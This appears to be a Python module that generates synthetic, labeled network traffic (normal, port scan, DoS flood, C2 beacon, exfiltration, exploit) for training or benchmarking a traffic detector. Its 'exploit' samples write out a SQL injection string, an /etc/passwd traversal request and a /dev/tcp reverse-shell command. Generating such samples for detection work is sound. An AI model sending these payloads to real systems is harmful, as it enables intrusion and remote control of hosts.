"""Realistic packet & flow generator for Normal, Scan, DoS, and Suspicious traffic (Cleartext & TLS Encrypted)."""

from __future__ import annotations

import os
import random
import struct

from .models import PacketRecord, TrafficClass
from .pcap_io import build_tls_client_hello, parse_tls_record


def _tls_app_data(length: int, rng: random.Random) -> bytes:
    """Create a realistic TLS 1.3 Application Data record (0x17 0x03 0x03 + ciphertext)."""
    body_len = max(16, length)
    ciphertext = bytes(rng.getrandbits(8) for _ in range(body_len))
    return struct.pack("!BHH", 0x17, 0x0303, body_len) + ciphertext


class TrafficGenerator:
    """Generates labeled network packets for simulation, PCAP export, and benchmarking."""

    def __init__(self, seed: int = 2026) -> None:
        self.rng = random.Random(seed)
        self._normal_ips = [f"10.0.1.{i}" for i in range(10, 45)]
        self._servers = ["192.168.10.20", "192.168.10.21", "192.168.10.50"]
        self._legit_snis = [
            "api.entreprise.fr",
            "portal.interne.local",
            "cdn.assets-static.net",
            "auth.sso-service.eu",
        ]

    def generate_normal_burst(
        self,
        start_ts: float,
        count: int = 8,
        encrypted: bool | None = None,
    ) -> list[PacketRecord]:
        packets: list[PacketRecord] = []
        ts = start_ts
        src_ip = self.rng.choice(self._normal_ips)
        dst_ip = self.rng.choice(self._servers)
        src_port = self.rng.randint(35000, 62000)
        use_enc = self.rng.random() < 0.55 if encrypted is None else encrypted

        if not use_enc and self.rng.random() < 0.25:
            # Normal DNS UDP query/response
            q_payload = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03api\x06local\x00\x00\x01\x00\x01"
            packets.append(
                PacketRecord(
                    timestamp=ts,
                    src_ip=src_ip,
                    dst_ip="192.168.10.2",
                    src_port=src_port,
                    dst_port=53,
                    protocol="UDP",
                    length=42 + len(q_payload),
                    payload=q_payload,
                    is_encrypted=False,
                    ground_truth=TrafficClass.NORMAL,
                    scenario_tag="normal_dns",
                )
            )
            packets.append(
                PacketRecord(
                    timestamp=ts + 0.018,
                    src_ip="192.168.10.2",
                    dst_ip=src_ip,
                    src_port=53,
                    dst_port=src_port,
                    protocol="UDP",
                    length=96,
                    payload=q_payload + b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04\xc0\xa8\x0a\x14",
                    is_encrypted=False,
                    ground_truth=TrafficClass.NORMAL,
                    scenario_tag="normal_dns",
                )
            )
            return packets

        dst_port = 443 if use_enc else 80
        # 3-way handshake
        packets.append(
            PacketRecord(
                timestamp=ts,
                src_ip=src_ip,
                dst_ip=dst_ip,
                src_port=src_port,
                dst_port=dst_port,
                protocol="TCP",
                length=60,
                tcp_flags=0x02,  # SYN
                is_encrypted=use_enc,
                ground_truth=TrafficClass.NORMAL,
                scenario_tag="normal_https" if use_enc else "normal_http",
            )
        )
        ts += 0.012
        packets.append(
            PacketRecord(
                timestamp=ts,
                src_ip=dst_ip,
                dst_ip=src_ip,
                src_port=dst_port,
                dst_port=src_port,
                protocol="TCP",
                length=60,
                tcp_flags=0x12,  # SYN+ACK
                is_encrypted=use_enc,
                ground_truth=TrafficClass.NORMAL,
                scenario_tag="normal_https" if use_enc else "normal_http",
            )
        )
        ts += 0.015
        packets.append(
            PacketRecord(
                timestamp=ts,
                src_ip=src_ip,
                dst_ip=dst_ip,
                src_port=src_port,
                dst_port=dst_port,
                protocol="TCP",
                length=52,
                tcp_flags=0x10,  # ACK
                is_encrypted=use_enc,
                ground_truth=TrafficClass.NORMAL,
                scenario_tag="normal_https" if use_enc else "normal_http",
            )
        )

        if use_enc:
            sni = self.rng.choice(self._legit_snis)
            ch_payload = build_tls_client_hello(sni)
            ts += 0.02
            packets.append(
                PacketRecord(
                    timestamp=ts,
                    src_ip=src_ip,
                    dst_ip=dst_ip,
                    src_port=src_port,
                    dst_port=443,
                    protocol="TCP",
                    length=52 + len(ch_payload),
                    tcp_flags=0x18,
                    payload=ch_payload,
                    is_encrypted=True,
                    tls=parse_tls_record(ch_payload),
                    ground_truth=TrafficClass.NORMAL,
                    scenario_tag="normal_https",
                )
            )

        for i in range(max(2, count - 4)):
            ts += self.rng.uniform(0.06, 0.32)
            outbound = (i % 3 == 0)
            p_src, p_dst = (src_ip, dst_ip) if outbound else (dst_ip, src_ip)
            sp, dp = (src_port, dst_port) if outbound else (dst_port, src_port)
            if use_enc:
                sz = self.rng.randint(140, 420) if outbound else self.rng.randint(450, 1280)
                payload = _tls_app_data(sz, self.rng)
                tls_meta = parse_tls_record(payload)
            else:
                payload = (
                    b"GET /api/v1/status HTTP/1.1\r\nHost: portal.interne.local\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
                    if outbound
                    else b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"status\":\"healthy\",\"items\":[1,2,3]}"
                )
                tls_meta = None
            packets.append(
                PacketRecord(
                    timestamp=ts,
                    src_ip=p_src,
                    dst_ip=p_dst,
                    src_port=sp,
                    dst_port=dp,
                    protocol="TCP",
                    length=52 + len(payload),
                    tcp_flags=0x18,
                    payload=payload,
                    is_encrypted=use_enc,
                    tls=tls_meta,
                    ground_truth=TrafficClass.NORMAL,
                    scenario_tag="normal_https" if use_enc else "normal_http",
                )
            )
        return packets

    def generate_scan_burst(
        self,
        start_ts: float,
        port_count: int = 18,
        encrypted: bool = False,
        stealth_flags: bool = False,
    ) -> list[PacketRecord]:
        packets: list[PacketRecord] = []
        scanner_ip = f"172.16.99.{self.rng.randint(10, 90)}"
        target_ip = self.rng.choice(self._servers)
        ts = start_ts
        ports = self.rng.sample(
            [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080, 8443, 9200, 27017, 5000, 5900, 9090],
            min(port_count, 22),
        )
        for idx, dport in enumerate(ports):
            ts += self.rng.uniform(0.01, 0.04)
            flags = 0x29 if (stealth_flags and idx % 3 == 0) else 0x02  # XMAS or SYN
            payload = b""
            tls_meta = None
            if encrypted and idx % 4 == 0:
                payload = build_tls_client_hello(f"probe-{dport}.internal")
                tls_meta = parse_tls_record(payload)
                flags = 0x18
            packets.append(
                PacketRecord(
                    timestamp=ts,
                    src_ip=scanner_ip,
                    dst_ip=target_ip,
                    src_port=self.rng.randint(40000, 60000),
                    dst_port=dport,
                    protocol="TCP",
                    length=54 + len(payload),
                    tcp_flags=flags,
                    payload=payload,
                    is_encrypted=encrypted,
                    tls=tls_meta,
                    ground_truth=TrafficClass.SCAN,
                    scenario_tag="scan_tls" if encrypted else "scan_syn",
                )
            )
        return packets

    def generate_dos_burst(
        self,
        start_ts: float,
        packet_count: int = 36,
        encrypted: bool = False,
    ) -> list[PacketRecord]:
        packets: list[PacketRecord] = []
        attacker_ip = f"203.0.113.{self.rng.randint(2, 250)}"
        target_ip = self._servers[0]
        ts = start_ts
        src_port = self.rng.randint(30000, 60000)

        for i in range(packet_count):
            ts += self.rng.uniform(0.002, 0.008)  # 125 - 500 pps burst
            if encrypted:
                # Encrypted HTTPS/TLS flood on port 443 (payload looks like benign TLS AppData)
                if i == 0:
                    payload = build_tls_client_hello("api.entreprise.fr")
                else:
                    payload = _tls_app_data(self.rng.randint(420, 980), self.rng)
                packets.append(
                    PacketRecord(
                        timestamp=ts,
                        src_ip=attacker_ip,
                        dst_ip=target_ip,
                        src_port=src_port,
                        dst_port=443,
                        protocol="TCP",
                        length=52 + len(payload),
                        tcp_flags=0x18,
                        payload=payload,
                        is_encrypted=True,
                        tls=parse_tls_record(payload),
                        ground_truth=TrafficClass.DOS,
                        scenario_tag="dos_tls_flood",
                    )
                )
            else:
                if i % 2 == 0:
                    # Cleartext SYN flood
                    packets.append(
                        PacketRecord(
                            timestamp=ts,
                            src_ip=attacker_ip,
                            dst_ip=target_ip,
                            src_port=self.rng.randint(1024, 65000),
                            dst_port=80,
                            protocol="TCP",
                            length=60,
                            tcp_flags=0x02,
                            is_encrypted=False,
                            ground_truth=TrafficClass.DOS,
                            scenario_tag="dos_syn_flood",
                        )
                    )
                else:
                    payload = f"GET /flood?id={i} HTTP/1.1\r\nHost: target\r\n\r\n".encode("ascii")
                    packets.append(
                        PacketRecord(
                            timestamp=ts,
                            src_ip=attacker_ip,
                            dst_ip=target_ip,
                            src_port=src_port,
                            dst_port=80,
                            protocol="TCP",
                            length=52 + len(payload),
                            tcp_flags=0x18,
                            payload=payload,
                            is_encrypted=False,
                            ground_truth=TrafficClass.DOS,
                            scenario_tag="dos_http_flood",
                        )
                    )
        return packets

    def generate_suspicious_burst(
        self,
        start_ts: float,
        variant: str = "auto",
        encrypted: bool = False,
    ) -> list[PacketRecord]:
        packets: list[PacketRecord] = []
        host_ip = self.rng.choice(self._normal_ips)
        c2_ip = f"198.51.100.{self.rng.randint(10, 200)}"
        ts = start_ts

        if variant == "auto":
            variant = self.rng.choice(["c2_beacon", "exfiltration", "exploit"])

        if encrypted:
            # Encrypted suspicious traffic uses port 443 & benign-looking SNI so DPI signatures miss it!
            src_port = self.rng.randint(41000, 59000)
            ch_payload = build_tls_client_hello("cdn-updates-sync.com")
            packets.append(
                PacketRecord(
                    timestamp=ts,
                    src_ip=host_ip,
                    dst_ip=c2_ip,
                    src_port=src_port,
                    dst_port=443,
                    protocol="TCP",
                    length=52 + len(ch_payload),
                    tcp_flags=0x18,
                    payload=ch_payload,
                    is_encrypted=True,
                    tls=parse_tls_record(ch_payload),
                    ground_truth=TrafficClass.SUSPICIOUS,
                    scenario_tag=f"suspicious_tls_{variant}",
                )
            )
            if variant == "exfiltration":
                # Heavy asymmetric outbound encrypted upload chunks
                for _ in range(8):
                    ts += self.rng.uniform(0.05, 0.14)
                    pl = _tls_app_data(self.rng.randint(900, 1320), self.rng)
                    packets.append(
                        PacketRecord(
                            timestamp=ts,
                            src_ip=host_ip,
                            dst_ip=c2_ip,
                            src_port=src_port,
                            dst_port=443,
                            protocol="TCP",
                            length=52 + len(pl),
                            tcp_flags=0x18,
                            payload=pl,
                            is_encrypted=True,
                            tls=parse_tls_record(pl),
                            ground_truth=TrafficClass.SUSPICIOUS,
                            scenario_tag="suspicious_tls_exfiltration",
                        )
                    )
            else:
                # Periodic fixed-interval C2 beacon over TLS 443 (low IAT jitter!)
                interval = 0.25
                for _ in range(8):
                    ts += interval + self.rng.uniform(-0.008, 0.008)
                    pl = _tls_app_data(128, self.rng)
                    packets.append(
                        PacketRecord(
                            timestamp=ts,
                            src_ip=host_ip,
                            dst_ip=c2_ip,
                            src_port=src_port,
                            dst_port=443,
                            protocol="TCP",
                            length=52 + len(pl),
                            tcp_flags=0x18,
                            payload=pl,
                            is_encrypted=True,
                            tls=parse_tls_record(pl),
                            ground_truth=TrafficClass.SUSPICIOUS,
                            scenario_tag="suspicious_tls_beacon",
                        )
                    )
            return packets

        # Cleartext suspicious variants
        src_port = self.rng.randint(41000, 59000)
        if variant == "exploit":
            payloads = [
                b"GET /search?q=' OR 1=1-- HTTP/1.1\r\nHost: app.local\r\n\r\n",
                b"POST /api/exec HTTP/1.1\r\n\r\n/bin/sh -i >& /dev/tcp/198.51.100.5/4444 0>&1",
                b"GET /../../etc/passwd HTTP/1.1\r\nHost: app.local\r\n\r\n",
            ]
            for pl in payloads:
                ts += 0.09
                packets.append(
                    PacketRecord(
                        timestamp=ts,
                        src_ip=c2_ip,
                        dst_ip=self._servers[0],
                        src_port=src_port,
                        dst_port=80,
                        protocol="TCP",
                        length=52 + len(pl),
                        tcp_flags=0x18,
                        payload=pl,
                        is_encrypted=False,
                        ground_truth=TrafficClass.SUSPICIOUS,
                        scenario_tag="suspicious_exploit",
                    )
                )
        elif variant == "exfiltration":
            for i in range(6):
                ts += 0.08
                pl = b"EXFIL_DATA:" + os.urandom(900)
                packets.append(
                    PacketRecord(
                        timestamp=ts,
                        src_ip=host_ip,
                        dst_ip=c2_ip,
                        src_port=src_port,
                        dst_port=8080,
                        protocol="TCP",
                        length=52 + len(pl),
                        tcp_flags=0x18,
                        payload=pl,
                        is_encrypted=False,
                        ground_truth=TrafficClass.SUSPICIOUS,
                        scenario_tag="suspicious_exfil",
                    )
                )
        else:
            # Periodic C2 beacon cleartext
            for i in range(7):
                ts += 0.25 + self.rng.uniform(-0.006, 0.006)
                pl = f"GET /beacon?id=host42&seq={i} HTTP/1.1\r\nUser-Agent: CobaltStrike\r\n\r\n".encode("ascii")
                packets.append(
                    PacketRecord(
                        timestamp=ts,
                        src_ip=host_ip,
                        dst_ip=c2_ip,
                        src_port=src_port,
                        dst_port=80,
                        protocol="TCP",
                        length=52 + len(pl),
                        tcp_flags=0x18,
                        payload=pl,
                        is_encrypted=False,
                        ground_truth=TrafficClass.SUSPICIOUS,
                        scenario_tag="suspicious_c2_beacon",
                    )
                )
        return packets

    def generate_mixed_dataset(
        self,
        start_ts: float = 1_700_000_000.0,
        rounds: int = 20,
        encrypted_only: bool | None = None,
    ) -> list[PacketRecord]:
        """Generate a balanced chronological dataset across all 4 traffic classes."""
        all_packets: list[PacketRecord] = []
        ts = start_ts
        for idx in range(rounds):
            enc_norm = encrypted_only if encrypted_only is not None else (idx % 2 == 1)
            all_packets.extend(self.generate_normal_burst(ts, count=8, encrypted=enc_norm))
            ts += 1.2
            if idx % 3 == 0:
                all_packets.extend(self.generate_scan_burst(ts, port_count=16, encrypted=bool(encrypted_only)))
                ts += 1.0
            elif idx % 3 == 1:
                all_packets.extend(self.generate_dos_burst(ts, packet_count=32, encrypted=bool(encrypted_only)))
                ts += 1.0
            else:
                variant = ["c2_beacon", "exfiltration", "exploit"][(idx // 3) % 3]
                if encrypted_only and variant == "exploit":
                    variant = ["c2_beacon", "exfiltration"][(idx // 3) % 2]
                all_packets.extend(self.generate_suspicious_burst(ts, variant=variant, encrypted=bool(encrypted_only)))
                ts += 2.2
        all_packets.sort(key=lambda p: p.timestamp)
        return all_packets
